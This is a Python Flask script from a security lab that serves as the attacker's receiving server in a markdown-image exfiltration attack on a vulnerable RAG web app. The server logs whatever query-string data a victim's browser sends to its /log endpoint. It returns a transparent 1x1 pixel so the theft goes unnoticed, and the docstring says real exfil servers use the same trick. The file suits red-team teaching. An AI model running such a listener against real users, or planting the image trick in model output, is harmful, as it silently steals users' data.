"""Lab 3 attacker listener — the exfil receiver.

When the vulnerable frontend (web/app.py) renders a markdown image tag whose
URL points here, the browser silently GETs this endpoint with the
attacker-controlled query string. This server logs every request to
attacker_log.txt so you can see what got exfiltrated.

Returns a 1x1 transparent PNG so the browser doesn't draw a broken-image
icon — production exfil servers do the same.

Run on a separate terminal:
    cd target-2-rag
    source .venv/bin/activate
    python web/attacker_server.py
"""

from __future__ import annotations

import base64
from datetime import datetime
from pathlib import Path

from flask import Flask, request

LOG_FILE = Path(__file__).parent / "attacker_log.txt"

# 1x1 transparent PNG, base64-decoded once at import.
PIXEL = base64.b64decode(
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkAAIAAAoAAv/lxKUAAAAASUVORK5CYII="
)

app = Flask(__name__)


@app.route("/log", methods=["GET"])
def log() -> tuple[bytes, int, dict[str, str]]:
    line = (
        f"[{datetime.now().isoformat(timespec='seconds')}] "
        f"path={request.path} "
        f"full_url={request.url} "
        f"params={dict(request.args)} "
        f"ua={request.headers.get('User-Agent', '')!r}\n"
    )
    LOG_FILE.write_text(LOG_FILE.read_text() + line if LOG_FILE.exists() else line, encoding="utf-8")
    print(line, end="", flush=True)
    return PIXEL, 200, {"Content-Type": "image/png", "Cache-Control": "no-store"}


@app.route("/", methods=["GET"])
def index() -> str:
    return (
        "attacker exfil listener.\n"
        "endpoint: GET /log?<anything>=<anything>\n"
        f"log file: {LOG_FILE}\n"
    )


if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5001, debug=False)
